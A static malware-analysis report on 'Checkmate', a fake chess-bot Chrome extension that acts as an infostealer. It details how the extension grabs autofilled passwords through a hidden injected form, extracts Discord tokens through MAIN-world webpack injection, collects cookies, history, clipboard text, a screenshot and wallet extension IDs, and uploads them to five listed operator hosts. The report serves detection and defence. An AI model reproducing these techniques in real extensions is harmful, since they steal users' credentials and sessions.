---
title: "PWS:Win32/unknown!js_checkmate"
description: "A 198,243-byte ZIP archive containing a 14-file Chrome Manifest V3 extension (JavaScript, HTML, CSS, PNG icons and a WOFF2 font). The manifest names the extension Checkmate version 1.0.0 with the description 'Chess bots for your browser.'; ZIP entry timestamps span 2026-09-04 to 2026-12-06 and can be altered. No relation to earlier builds or families is established from the package."
authors: [Y2GX64]
category: Malware Analysis
date: 2026-12-14
---

*Analysis date: 14 December 2026. Static-only reading of the 14 package files in the ZIP archive and the decoded `background.js` and `popup.js` copies; no browser run or network capture exists for this sample.*

## Summary

The sample is a Chrome Manifest V3 extension package presented as `Checkmate` with the description `Chess bots for your browser.`. It contains a decoy chess settings popup and a background service worker whose first-party scripts are obfuscated with a string-array layer. The decoded code shows that pressing the gate button labelled `TURN ON` starts a collector that reads cookies, history, the clipboard, an autofilled credential form, a screenshot, Discord session tokens and wallet-extension presence, then packs the results into a JSZip archive and uploads the archive to one of five operator hosts.

**The "Checkmate" extension uses a chess-bot settings panel as a decoy while its service worker collects browser cookies, autofilled credentials, Discord tokens, history, clipboard text and a screenshot and posts them in a staged archive to `connect.corelabs.cv` with four failover hosts.**

All findings are read from the package and do not show browser execution. The package was not loaded into a browser, no coded URL or host was contacted, and no network reply was observed; runtime efficacy of the autofill collection, the Discord extraction, the screenshot and the upload acceptance is therefore not established.

| | |
|---|---|
| Sample | `checkmate.zip` - ZIP archive containing a Chrome Manifest V3 extension, 198,243 bytes, 14 files (463,869 bytes uncompressed) |
| SHA-256 | `bf811c08240f1d7d1c08434602f13fe81ce134e949d5719f77cf221851222618` |
| Detection-style name | `PWS:Win32/unknown!js_checkmate` (converted from the unverified case label `PWSWIn32Unknown!js_chess`; not a checked Microsoft detection; the `Win32` platform label does not match the observed browser-extension JavaScript package) |
| Header timestamp | ZIP entry timestamps range from 2026-09-04 20:21 to 2026-12-06 19:40; ZIP metadata can be altered |
| Environment | static analysis only |
| Evidence | static reading of all 14 package files and the decoded `background.js` and `popup.js` copies; no runtime evidence |

A standalone execution-chain report accompanies this post.

## Concepts used in this sample

- **Chrome Manifest V3 extension.** A browser add-on packaged as HTML, CSS, JavaScript and assets with a `manifest.json` that declares permissions, a service worker and an action popup; Manifest V3 service workers are event-driven and have no DOM.
- **Service worker.** The extension background script started and stopped by Chrome to handle extension events such as runtime messages, notifications and tab operations.
- **MAIN-world injection.** `chrome.scripting.executeScript` with `world: "MAIN"` runs a function in the page's own JavaScript context rather than an isolated extension content-script context, so page globals such as `window.webpackChunkdiscord_app` are visible.
- **Autofill.** A browser feature that fills saved email and password values into matching login form fields; an off-screen form added to an arbitrary page can receive those values if the browser chooses to autofill it.
- **Netscape cookie file.** A tab-separated plain-text cookie format with the header `# Netscape HTTP Cookie File`, widely accepted by command-line HTTP tools.
- **Failover upload.** Sending the same HTTP request to an ordered list of hosts and stopping at the first success; here the same multipart body is sent to five `/upload` URLs in sequence.

## High-level overview

<figure class="art-fig art-diagram"><div class="fig-head"><div class="fig-title">At a glance: extension chain</div><div class="fig-sub">Code-derived path from the popup gate to the upload failover; the dashed box is work not performed in this static-only analysis.</div></div><div class="fig-draw" role="img" aria-label="Static execution chain: gate click starts harvest, collectors run, archive is built and posted to upload hosts; browser run was not performed"><svg viewBox="0 0 920 260" width="920" height="260" xmlns="http://www.w3.org/2000/svg" font-family="inherit" font-size="11.5">
<defs><marker id="arr" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#687067"/></marker></defs>
<g fill="#fffdf7" stroke="#687067" stroke-width="1.2">
<rect x="10" y="18" width="132" height="78" rx="5"/>
<rect x="166" y="18" width="142" height="78" rx="5"/>
<rect x="332" y="18" width="172" height="78" rx="5"/>
<rect x="528" y="18" width="156" height="78" rx="5"/>
<rect x="708" y="18" width="172" height="78" rx="5"/>
<rect x="10" y="144" width="420" height="78" rx="5" stroke-dasharray="5 3"/>
<rect x="470" y="144" width="440" height="78" rx="5"/>
</g>
<g fill="#1f221f" font-size="11.5">
<text x="20" y="39" font-size="12.5" font-weight="600">1. Gate click</text><text x="20" y="56">Popup TURN ON</text><text x="20" y="71">sends START_CHECKMATE</text><text x="20" y="86" fill="#687067">from the code</text>
<text x="176" y="39" font-size="12.5" font-weight="600">2. Start harvest</text><text x="176" y="56">F3 starts F4, waits 10 s</text><text x="176" y="71">writes checkmateActive</text><text x="176" y="86" fill="#687067">from the code</text>
<text x="342" y="39" font-size="12.5" font-weight="600">3. Collectors in parallel</text><text x="342" y="56">cookies, history, screenshot</text><text x="342" y="71">clipboard, autofill form,</text><text x="342" y="86">Discord token, wallets</text>
<text x="538" y="39" font-size="12.5" font-weight="600">4. Recon</text><text x="538" y="56">geo-IP lookups, userinfo</text><text x="538" y="71">Google session check</text><text x="538" y="86" fill="#687067">from the code</text>
<text x="718" y="39" font-size="12.5" font-weight="600">5. Archive and upload</text><text x="718" y="56">JSZip data.zip + metadata</text><text x="718" y="71">POST /upload failover</text><text x="718" y="86" fill="#687067">five hosts</text>
<text x="20" y="165" font-size="12.5" font-weight="600">Not performed</text><text x="20" y="182">Browser run, autofill, Discord token, upload acceptance</text><text x="20" y="197">and server responses are not established in this static-only analysis.</text>
<text x="480" y="165" font-size="12.5" font-weight="600">Reply surface</text><text x="480" y="182">Upload reply read only for response.ok and status; body never read.</text><text x="480" y="197">STOP_CHECKMATE handled, no packaged sender; no download or command branch.</text>
</g>
<g stroke="#687067" stroke-width="1.3" fill="none" marker-end="url(#arr)">
<path d="M142 57 L164 57"/><path d="M308 57 L330 57"/><path d="M504 57 L526 57"/><path d="M684 57 L706 57"/><path d="M794 96 L794 142"/>
</g>
</svg></div></figure>

The popup and the service worker implement two separate paths. The popup path is local cover activity: it renders a chess-bot settings interface with model, thread, multi-PV and depth controls, stores settings under `checkmateSettings` in `chrome.storage.sync` or `chrome.storage.local` or `window.localStorage`, and sends a `GET_CHECKMATE_STATUS` query on load. The service worker path handles three internal messages: `START_CHECKMATE`, `STOP_CHECKMATE` and `GET_CHECKMATE_STATUS`.

`START_CHECKMATE` is sent by the popup `TURN ON` button. The service worker starts `runBackgroundHarvest` without awaiting it, sends decoy progress text, waits 10 seconds, writes `checkmateActive` and `checkmateSince` to `chrome.storage.local`, creates an `Enabled! Good luck at the board.` notification and replies to the popup, which then reveals the chess settings panel. During the same window the harvest reads all cookies, injects a hidden email/password form into every non-`chrome://` tab, queries Discord tabs or opens an inactive Discord tab to call `getToken()` in the page MAIN world, reads up to 1,000 history entries, captures the visible tab as JPEG, reads clipboard text through a page injection and checks five wallet extension IDs. It also performs geo-IP and Google account checks.

When the collectors settle, the service worker adds the collected text and image files to a JSZip archive and uploads a multipart POST containing `user_id=937918125`, `archive=data.zip`, `screenshot=screen.jpg` and a metadata JSON object. The upload routine tries `https://connect.corelabs.cv/upload`, then four failover hosts, with a 45-second timeout per host; the upload response body is never read and no reply-driven command channel exists. A Telegram branch is present in the code but inactive because `MODE` is `SERVER` and `BOT_TOKEN` is empty.

## Indicators of compromise

### Files

No file was written to disk by a browser run because the extension was not loaded. The paths below are the package members as extracted statically into the case; they are present before any execution and are listed as `Pre-existing` with that caveat. All 14 package files are listed; `icon.png` is byte-identical to `icon128.png`.

| Path | Status | Hash | Role |
|---|---|---|---|
| `sample/checkmate.zip` | Pre-existing | `bf811c08240f1d7d1c08434602f13fe81ce134e949d5719f77cf221851222618` | ZIP archive containing the extension package |
| `sample/package/manifest.json` | Pre-existing | `e97b432de848a85cc3923fd40efb872baaa1033b3ca9edd3473a8004796997ce` | Manifest V3 header with cookies, history, tabs, scripting, clipboardRead and `<all_urls>` permissions |
| `sample/package/background.js` | Pre-existing | `1b7b18bbda12e2dd7d30b87fb54c02af1f6673afcb5646cda9cae541d0cc70bb` | Obfuscated service worker; collector, archive and upload code |
| `sample/package/popup.js` | Pre-existing | `14804cfe04e56b17cc56b895e9a882e973be5d9df22590fbba794a1a086ec62c` | Obfuscated popup script; gate button and decoy settings UI |
| `sample/package/engine.js` | Pre-existing | `eb24b2fc8544324caa6a6aecf90502e9b372d9d749751b55745f0ec90142ce62` | Plaintext Discord tab query and MAIN-world token extractor |
| `sample/package/jszip.min.js` | Pre-existing | `acc7e41455a80765b5fd9c7ee1b8078a6d160bbbca455aeae854de65c947d59e` | Vendored stock JSZip v3.10.1 archive builder |
| `sample/package/popup.html` | Pre-existing | `925b82d33a2fde093e5031af1ba6816b57e42486531e4cf43ef13753126f08b1` | Popup page loading `popup.css` and `popup.js` |
| `sample/package/popup.css` | Pre-existing | `0fbcee9b23cff578c9edcad689e3d189ea8c52988674364e75c327f70bcbdf72` | Popup stylesheet with local WOFF2 font reference |
| `sample/package/icon16.png` | Pre-existing | `8315bbf453d267d20ac88eb2ee48f8709c57e616583e233154367671897e69ec` | Extension icon asset |
| `sample/package/icon32.png` | Pre-existing | `30aa7cea11cc987c5aea09c54ece109bb2b8e38760f1e695a22991e4ed8b6989` | Extension icon asset |
| `sample/package/icon48.png` | Pre-existing | `1b1590b654f1d0235f392b5eacd4d3ffd90eff197ca761a82c3d9cf2341daf3a` | Extension icon asset |
| `sample/package/icon128.png` | Pre-existing | `fcf9e4699aa2f1789d88392d122b95c90ca4a38ac8129f985327fcc447c53738` | Extension icon asset |
| `sample/package/icon.png` | Pre-existing | `fcf9e4699aa2f1789d88392d122b95c90ca4a38ac8129f985327fcc447c53738` | Extension icon asset; byte-identical to `icon128.png` |
| `sample/package/fonts/LICENSE` | Pre-existing | `9e7f12fafee50a9b4f7b3004c0fa58990805620d9debb0daf7f75de0d3ad5548` | SIL Open Font License 1.1 for Open Sans |
| `sample/package/fonts/open-sans-latin-wght-normal.woff2` | Pre-existing | `d8e4fe0452aa2076429a9bb5d8757d00a994dd95986cf950e9a1a371b9a072a0` | Local Open Sans font asset |

No file drop or download is performed by the packaged code. The only files named by the extension at run time are entries inside the JSZip archive (`cookies.txt`, `roblox_cookies.txt`, `google_cookies.txt`, `userinfo.txt`, `discord_tokens.txt`, `history.txt`, `screenshot.jpg`, `wallets.txt`, `passwords.txt`, `clipboard.txt`) and the multipart field names `archive=data.zip` and `screenshot=screen.jpg`. No exfiltration bundle was created in this analysis because the extension was not executed.

### Registry

No registry key is read or written; a Chrome extension has no Windows registry API in its JavaScript context and the package calls none. None observed.

### Mutexes

None observed. The package uses no mutex or lock API, and no browser run was performed.

### Command lines

```text
None observed. The package defines no process command line; Chrome starts the service worker for the extension.
```

### Network

All entries are read from the decoded code or plaintext script; none was contacted.

| Indicator | Role |
|---|---|
| `https://connect.corelabs.cv/upload` | primary multipart upload endpoint at harvest end; also the first entry of the failover list (`bg:23`, `bg:661-721`) |
| `https://app.xmods.vg/upload` | failover upload endpoint 2 in `DOMAINS` order (`bg:25`) |
| `https://app.xmods.co/upload` | failover upload endpoint 3 in `DOMAINS` order (`bg:25`) |
| `https://connect.corelab.cv/upload` | failover upload endpoint 4 in `DOMAINS` order (`bg:25`) |
| `https://ok.zombietools.at/upload` | failover upload endpoint 5 in `DOMAINS` order (`bg:25`) |
| `http://ip-api.com/json` | first geo-IP lookup over plain HTTP; reads `status`, `query` and `countryCode` (`bg:574`) |
| `https://ipinfo.io/json` | second geo-IP lookup; reads `ip` and `country` (`bg:578`) |
| `https://ipapi.co/json/` | third geo-IP lookup; reads `ip` and `country_code` (`bg:606`) |
| `https://myaccount.google.com/?pli=1` | Google session check with `credentials:"include"`; tests `response.url` (`bg:633`) |
| `https://discord.com/channels/@me` | inactive tab opened when no Discord tab is ready for token extraction; tab removed in `finally` (`engine:1`, `engine:77`) |
| `discord.com` | existing-tab query pattern `*://*.discord.com/*` for token extraction (`engine:54`) |
| `discordapp.com` | existing-tab query pattern `*://*.discordapp.com/*` for token extraction (`engine:54`) |
| `https://api.telegram.org` | base of the inactive Telegram branch; URLs are constructed as `https://api.telegram.org/bot<BOT_TOKEN>/sendPhoto` and `/sendDocument` with `chat_id=937918125` (`bg:298`, `bg:307`) |

`\*://*.discord.com/*` and `\*://*.discordapp.com/*` are tab query patterns, not connection endpoints. `ip-api.com`, `ipinfo.io`, `ipapi.co`, `myaccount.google.com`, `discord.com`, `discordapp.com` and `api.telegram.org` are public or third-party services used by the code; they are not operator infrastructure. The five upload hosts with path `/upload` are operator endpoints read from `background.js`.

### Other indicators

| Indicator | Role |
|---|---|
| `937918125` | `CHAT_ID` constant used as multipart `user_id` and Telegram `chat_id` (`bg:20`, `bg:319`) |
| `source_theme=checkmate` | metadata tag `source_theme: "checkmate"` in the upload metadata JSON (`bg:318`) |
| `START_CHECKMATE` | internal extension message sent by the popup gate to start the harvest (`bg:40`, `popup:1459`) |
| `STOP_CHECKMATE` | internal message handled by the service worker; no packaged sender exists (`bg:66`) |
| `GET_CHECKMATE_STATUS` | internal status query sent by the popup on load (`bg:82`, `popup:1533`) |
| `CHECKMATE_PROGRESS` | internal progress message from the service worker to the popup (`bg:118`, `popup:1366`) |
| `.ROBLOSECURITY` | Roblox cookie name tested for presence and reported in metadata `stats.roblox` (`bg:258`) |
| `checkmateActive` | `chrome.storage.local` activation flag written by `handleCheckmateEnable` (`bg:127`) |
| `checkmateSince` | `chrome.storage.local` activation timestamp written by `handleCheckmateEnable` (`bg:128`) |
| `checkmateSettings` | local settings key for the decoy chess interface (`popup:50`) |
| `nkbihfbeogaeaoehlefnkodbefgpgknn` | MetaMask extension ID probed by `scanWallets`; third-party identifier, not operator infrastructure (`bg:417-437`) |
| `bfnaelmomeimhlpmgjnjophhpkkoljpa` | Phantom extension ID probed by `scanWallets`; third-party identifier (`bg:417-437`) |
| `ibnejdfjmmkpcnlpebklmnkoeoihofec` | TronLink extension ID probed by `scanWallets`; third-party identifier (`bg:417-437`) |
| `fnjhmkhhmkbjkkabndcnnogagogbneec` | Ronin extension ID probed by `scanWallets`; third-party identifier (`bg:417-437`) |
| `egjidjbpglichdcondbcbdnbeeppgdph` | Trust Wallet extension ID probed by `scanWallets`; third-party identifier (`bg:417-437`) |

## Execution flow

### 1. Delivery and package structure

The sample is a ZIP archive, not a PE. `manifest.json` declares `manifest_version` 3, name `Checkmate`, version `1.0.0`, description `Chess bots for your browser.`, permissions `cookies`, `history`, `activeTab`, `scripting`, `tabs`, `clipboardRead`, `notifications` and `storage`, host permission `<all_urls>`, service worker `background.js` and popup `popup.html`. No content scripts, web-accessible resources, externally connectable messaging or update URL are declared. `background.js` and `popup.js` are each one minified obfuscated line; `engine.js` and `jszip.min.js` are plaintext. Evidence: read from the code only (`sample/package/manifest.json`, decoded scripts F1-F25). Network activity: Not established; no browser run or installation step was performed.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Malvertising videos</div><div class="fig-sub">YouTube search for recent chess-cheat uploads</div></div><div class="fig-draw"><img src="/shared/img/checkmate/malvertising-videos.png" alt="YouTube recently-uploaded search results showing chess cheat promotion videos, thumbnails reading CHESS.COM CHEATS and AI CHEAT NO BAN, with descriptions linking to checkmate.xmods.vg" width="1277" height="715" loading="lazy" /></div><div class="fig-cap">Promotional videos for chess cheat extensions link to the distribution page; one example shows 6.8K views and another 21K views.</div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Distribution page install guide</div><div class="fig-sub">checkmate.xmods.vg, step 4 of 7</div></div><div class="fig-draw"><img src="/shared/img/checkmate/install-guide-site.png" alt="Install guide page on checkmate.xmods.vg with browser tabs Chrome, Edge, Brave, Opera and Vivaldi and a seven-step list: download the ZIP, unzip it, open the extensions page, turn on Developer mode, load the unpacked folder, pin the icon, open it and set up" width="1415" height="512" loading="lazy" /></div><div class="fig-cap">The site walks the visitor through loading the unpacked ZIP as a Chrome extension in Developer mode, with the same guide for Edge, Brave, Opera and Vivaldi.</div></figure>

### 2. Popup bootstrap and gate screen

The popup HTML loads `popup.css` and `popup.js` (`popup.html:7-8`). The `init` IIFE (F21, `popup:1517-1559`) fills the core-count note from `navigator.hardwareConcurrency`, calls `store.load()` raced against a 1,500 ms timeout, sanitizes and renders settings, sends `GET_CHECKMATE_STATUS` to the service worker, and reveals the settings panel if the reply reports `active`. Otherwise the gate screen remains visible with the button `#turnBtn` labelled `TURN ON` and status text loaded from the page. The settings store (F23) reads and writes `checkmateSettings` in `chrome.storage.sync`, `chrome.storage.local` or `window.localStorage`; the UI handlers (F24) only change DOM state, timers and local storage. Evidence: read from the code only (F21, F23, F24). Network activity: Not established; the popup path issues no external request in the code.

### 3. Activation gate and delayed enabled state

On `#turnBtn` click (F20, `popup:1431-1516`), the handler marks the button busy, sets the label `SYNCING…`, sets status text `Syncing engine profiles & opening book...`, sets the gate LED to `warn` and sends `chrome.runtime.sendMessage({action:"START_CHECKMATE"})`. The service worker listener (F1, `bg:27-92`) dispatches `START_CHECKMATE` to `handleCheckmateEnable` (F3, `bg:104-147`). F3 sends progress 10 with `Syncing engine profiles & opening book...` through `notifyPopup` (F2), calls `runBackgroundHarvest()` (F4) without awaiting it and attaches a catch handler for `Checkmate bg sync:`, awaits `CHECKMATE_OPEN_DELAY_MS` (10,000 ms), writes `{checkmateActive:true, checkmateSince:Date.now()}` to `chrome.storage.local`, sends progress 100 `Enabled`, creates a basic notification titled `Checkmate` with message `Enabled! Good luck at the board.`, priority 2 and icon `icon128.png`, and resolves `{since}`. The listener replies `{success:true,result}` to the popup; the popup callback sets `ENABLED` and `Sync continues in background.`, calls `revealPanel()` (F22), which removes the gate class, hides `#gateStage`, shows `#page` and renders the decoy settings panel. Evidence: read from the code only (F20, F1, F3, F2, F22). Network activity: Not established; the activation messages are internal extension messages, while the harvest started by F3 performs network calls described in steps 5 to 9.

### 4. Cookie collection

At the start of `runBackgroundHarvest` (F4, `bg:184-352`), `getLocation()` (F11) is started immediately. The function returns `{http:0}` if `chrome.cookies` is absent. It reads every cookie with `chrome.cookies.getAll({})`, formats them with `formatNetscape` (F13, `bg:642-657`) as `cookies.txt`, and writes filtered subsets `roblox_cookies.txt` for cookies whose domain includes `roblox.com` and `google_cookies.txt` for domains containing `google.com` or `youtube.com`. It sets a `Yes` or `No` flag from the presence of a cookie named `.ROBLOSECURITY`. Evidence: read from the code only (F4, F13). Network activity: Not established; cookie access is local to the browser profile.

### 5. Discord token extraction

F4 starts `getDiscordTokens` (F18, `engine:47-139`) inside `Promise.all`. F18 queries tabs whose URL matches `*://*.discord.com/*` or `*://*.discordapp.com/*` and selects a tab with `status === "complete"`. If one exists, `chrome.scripting.executeScript` injects `__sp_discord_page_extract` (F17, `engine:10-45`) with `world: "MAIN"`. F17 polls `window.webpackChunkdiscord_app` up to 40 times at 500 ms intervals, pushes a payload with a callback that iterates `Object.values(o.c)`, finds an export whose `e.exports` has `setToken`, calls `e.exports.getToken()` and stores the result in `w.t`; it resolves `{token: w.t, tries}` when a token appears. If no ready tab exists, F18 creates an inactive tab at `https://discord.com/channels/@me`, waits for `chrome.tabs.onUpdated` status `complete` with a 25-second timeout, sleeps 1,500 ms, injects F17 again, and removes the created tab in `finally`. Diagnostics are recorded in `DISCORD_LAST_STATE` and `DISCORD_DIAG` (`OPEN_FAIL`, `LOAD_TIMEOUT`, `NO_WEB_SESSION`, `ERROR`). A returned token is written to `discord_tokens.txt` and metadata `findings.discord`. Evidence: read from the code only (F18, F17). Network activity: Not established; the code may open a Discord tab as a browser page, and no browser run or capture exists.

### 6. Autofill credential collection

F4 starts `harvestPasswords` (F5, `bg:353-413`) inside `Promise.all`. F5 enumerates every tab with `chrome.tabs.query({})`, skips tabs whose URL is missing or starts with `chrome://`, and injects an inline async function with `chrome.scripting.executeScript`. The injected function creates a `form` with `position:fixed`, `opacity:0` and `top:-9999px`, appends `input` elements with names `email` (`type=text`) and `password` (`type=password`), adds the form to `document.body`, waits 600 ms, reads the values, removes the form and returns `Url: <hostname>`, `User: <email>`, `Pass: <password>` when either value is non-empty. Results are joined and written to `passwords.txt`; per-tab and outer errors are swallowed. The comment in the sample code describes this as autofill capture. Evidence: read from the code only (F5). Network activity: Not established; the injected form runs in each page and makes no network request in the code.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Hidden credential form injection</div><div class="fig-sub">Injected function body from the decoded `background.js` copy (F5)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/harvest-passwords.png" alt="Decoded code creating a fixed, opacity 0 form at top -9999px with an email input and a password input, appending it to document body, waiting 600 ms, then returning Url, User and Pass lines when either value is non-empty" width="923" height="336" loading="lazy" /></div><div class="fig-cap">The injected function builds the off-screen `email` and `password` form, waits 600 ms for autofill, and returns the `Url/User/Pass` text block before removing the form.</div></figure>

### 7. History, screenshot, clipboard and wallet enumeration

F4 runs the following collectors in parallel with F5 and F18. `getHistory` (F8, `bg:478-489`) calls `chrome.history.search({text:"", maxResults:1000})` and formats entries as `[<lastVisitTime>] <url> (<title>)` into `history.txt`. `getScreenshot` (F7, `bg:460-477`) calls `chrome.tabs.captureVisibleTab(null,{format:"jpeg",quality:50})`, converts the data URL to a blob and stores it as `screenshot.jpg`. `getClipboard` (F9, `bg:490-556`) selects the active tab or the first tab whose URL does not start with `chrome://`, `chrome-extension://`, `edge://` or `about:`, injects a function that first tries `navigator.clipboard.readText()` and falls back to a hidden textarea focused and filled with `document.execCommand("paste")`, and writes non-empty text to `clipboard.txt`. `scanWallets` (F6, `bg:414-459`) fetches `chrome-extension://<id>/manifest.json` for MetaMask `nkbihfbeogaeaoehlefnkodbefgpgknn`, Phantom `bfnaelmomeimhlpmgjnjophhpkkoljpa`, TronLink `ibnejdfjmmkpcnlpebklmnkoeoihofec`, Ronin `fnjhmkhhmkbjkkabndcnnogagogbneec` and Trust Wallet `egjidjbpglichdcondbcbdnbeeppgdph`, appending `<Name> (Installed)` to `wallets.txt` on `response.ok`. Evidence: read from the code only (F8, F7, F9, F6). Network activity: Not established; the wallet probes use `chrome-extension://` URLs local to the browser and no external host is used by these collectors.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Visible-tab capture</div><div class="fig-sub">`getScreenshot` from the decoded `background.js` copy (F7)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/get-screenshot.png" alt="Decoded getScreenshot function awaiting chrome.tabs.captureVisibleTab with null, format jpeg and quality 50, fetching the returned data URL and returning its blob, returning null on error" width="534" height="274" loading="lazy" /></div><div class="fig-cap">The capture call uses `chrome.tabs.captureVisibleTab(null, {format:"jpeg", quality:50})` and converts the data URL to a blob.</div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Clipboard reader injection</div><div class="fig-sub">Injected function from the decoded `background.js` copy (F9)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/clipboard-inject.png" alt="Decoded clipboard probe trying navigator.clipboard.readText then a hidden fixed textarea at top -9999px opacity 0 focused and pasted with document.execCommand, returning the trimmed value" width="828" height="342" loading="lazy" /></div><div class="fig-cap">The probe first tries `navigator.clipboard.readText()` and falls back to a hidden textarea with `document.execCommand("paste")`.</div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Wallet manifest probe</div><div class="fig-sub">Fetch loop from the decoded `background.js` copy (F6)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/scan-wallets.png" alt="Decoded scanWallets loop fetching chrome-extension URLs with each wallet id plus manifest.json, appending the wallet name with Installed when response.ok, catching errors and returning null when nothing was found" width="626" height="194" loading="lazy" /></div><div class="fig-cap">Each candidate wallet ID is probed with `fetch("chrome-extension://" + id + "/manifest.json")` and appended as `<Name> (Installed)` on `response.ok`.</div></figure>

### 8. System, geo-IP and Google account checks

`getLocation` (F11, `bg:567-615`) performs sequential geo-IP lookups: `http://ip-api.com/json` over plain HTTP when `status === "success"` returns `{ip:query, country:countryCode}`; otherwise `https://ipinfo.io/json` returns `{ip,country}`; otherwise `https://ipapi.co/json/` returns `{ip,country:country_code}`; the default is `{ip:"Unknown",country:"??"}`. `getSystemInfo` (F10, `bg:557-566`) builds `userinfo.txt` from the IP and country, `navigator.userAgent`, `navigator.platform`, `navigator.hardwareConcurrency || "Unknown"` and `navigator.deviceMemory || "Unknown"`. If Google or YouTube cookies were collected, `checkGoogleValidity` (F12, `bg:623-641`) fetches `https://myaccount.google.com/?pli=1` with `credentials:"include"` and records `response.url.includes("myaccount.google.com")` as `Yes` or `No` in metadata `stats.google`. Evidence: read from the code only (F11, F10, F12). Network activity: Not established; the code would issue HTTP or HTTPS requests to the listed geo services and Google check URL, and no capture exists.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Geo-IP lookup URLs</div><div class="fig-sub">String-table entries behind `getLocation` in the decoded `background.js` copy (F11)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/geo-urls.png" alt="Decoded object holding the strings http://ip-api.com/json and https://ipinfo.io/json with the Unknown default and accessor helpers" width="392" height="218" loading="lazy" /></div><div class="fig-cap">The lookup URLs appear in the decoded string table, including `http://ip-api.com/json` over plain HTTP and the `ipinfo.io` fallback.</div></figure>

### 9. Archive assembly and upload failover

F4 adds `cookies.txt`, `roblox_cookies.txt`, `google_cookies.txt` and `userinfo.txt` to a `new JSZip()` archive, and conditionally adds `discord_tokens.txt`, `history.txt`, `screenshot.jpg`, `wallets.txt`, `passwords.txt` and `clipboard.txt`; then it calls `generateAsync({type:"blob"})`. A Telegram branch exists only when `CONFIG.MODE === "TELEGRAM"`; the shipped `BOT_TOKEN` is empty and `MODE` is `SERVER`, so the branch is inactive. In the server branch F4 builds `FormData` with `user_id=CHAT_ID` (`937918125`), `archive=data.zip`, `screenshot=screen.jpg` when a screenshot exists, and `metadata` JSON containing `ip`, `country`, `source_theme:"checkmate"`, `discord_state`, `discord_diag`, `hardware`, `stats` (`cookies` count, `roblox`, `google`) and `findings` (`passwords`, `wallets`, `clipboard`, `discord`). `spUploadEndpoints` (F14, `bg:661-721`) builds the ordered list `https://connect.corelabs.cv/upload`, `https://app.xmods.vg/upload`, `https://app.xmods.co/upload`, `https://connect.corelab.cv/upload`, `https://ok.zombietools.at/upload`. `spUploadWithFailover` (F16, `bg:736-789`) calls `spStampSentVia` (F15) to set `metadata.sent_via` to the current host, posts the form to each endpoint with a 45,000 ms `AbortController` timeout, returns the first `response.ok` response as success, and otherwise records the status or 0 and tries the next host. The upload response body is never read. Evidence: read from the code only (F4, F14, F15, F16). Network activity: Not established; the code defines multipart POST requests to five hosts, and no network was contacted.

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Archive entry names</div><div class="fig-sub">JSZip and `FormData` field strings from the decoded `background.js` copy (F4)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/archive-entries.png" alt="Decoded code listing the archive entry strings roblox_cookies.txt, google_cookies.txt, userinfo.txt, discord_tokens.txt, history.txt, screenshot.jpg, wallets.txt, passwords.txt and clipboard.txt plus the blob type, checkmate_data.zip, data.zip, archive, screen.jpg, chat_id, POST, screenshot and metadata field names" width="500" height="572" loading="lazy" /></div><div class="fig-cap">The decoded string table shows the archive entry names added to the JSZip object and the multipart field names `archive`, `data.zip`, `screenshot` and `metadata`.</div></figure>

<figure class="art-fig"><div class="fig-head"><div class="fig-title">Inactive Telegram branch</div><div class="fig-sub">`sendDocument` fetch from the decoded `background.js` copy (F4)</div></div><div class="fig-draw"><img src="/shared/img/checkmate/telegram-upload.png" alt="Decoded await fetch of https://api.telegram.org/bot concatenated with BOT_TOKEN and /sendDocument with a POST body" width="641" height="68" loading="lazy" /></div><div class="fig-cap">The Telegram upload constructs `https://api.telegram.org/bot` + `BOT_TOKEN` + `/sendDocument`; the shipped `BOT_TOKEN` is empty and `MODE` is `SERVER`, so this branch does not run.</div></figure>

### 10. Reply handling and commands

The reply-switch table for the upload and auxiliary requests follows. There is no command, payload, configuration or download branch in any reply consumer.

| Source | Reply value or field | Check reading it | Effect | Evidence |
|---|---|---|---|---|
| Upload endpoint (`connect.corelabs.cv/upload` and four failover hosts) | `response.ok === true` | `if (response && response.ok) return response;` | Stops failover; metadata `sent_via` already names the host; caller returns `{http:status}` | `bg:754-782` |
| Upload endpoint | non-2xx or fetch/abort error | loop continues; `response.status` or 0 recorded; per-host timeout 45,000 ms | Tries the next host in F14 order; after all fail returns `{ok:false,status}` | `bg:744-789`, `bg:341-343` |
| Upload endpoint | response body | not read | No effect; no command, download or reply branch exists | `bg:736-789` |
| Telegram (`api.telegram.org`) | HTTP response | ignored; `await fetch(...)`, result unused | No effect; branch inactive under `MODE:"SERVER"` and `BOT_TOKEN:""` | `bg:291-313` |
| `ip-api.com/json` | `status === "success"`, `query`, `countryCode` | equality check and field reads | Supplies `ip` and `country` to `userinfo.txt` and metadata; non-success falls to next provider | `bg:567-590` |
| `ipinfo.io/json` | `ip`, `country` | direct property reads | Supplies `ip` and `country`; parse or transport error falls to next provider | `bg:591-598` |
| `ipapi.co/json/` | `ip`, `country_code` | direct property reads | Supplies `ip` and `country`; error falls back to `{ip:"Unknown",country:"??"}` | `bg:599-614` |
| `myaccount.google.com` | `response.url` | `.includes("myaccount.google.com")` | `true` or `false` becomes metadata `stats.google` `Yes` or `No` | `bg:623-641` |
| Discord page | `w.t` from `getToken()` | truthiness after the `webpackChunkdiscord_app.push` callback | Token written to `discord_tokens.txt` and metadata `findings.discord`; failure sets diagnostic state | `engine:10-45`, `engine:47-139` |
| Extension message `START_CHECKMATE` | handler result | `.then` or `.catch` in F1 | Starts F3; replies `{success:true,result:{since}}` or `{success:false,error}`; popup reveals panel on success | `bg:39-64`, `popup:1470-1515` |
| Extension message `STOP_CHECKMATE` | callback | no packaged sender | Clears `checkmateActive` and `checkmateSince`, sends progress 100 `Disabled.`, replies `{success:true}` | `bg:66-81` |
| Extension message `GET_CHECKMATE_STATUS` | stored flags | callback reads `active` and `since` | Returns `{active,since}`; popup reveals panel if active | `bg:82-90`, `popup:1547-1556` |
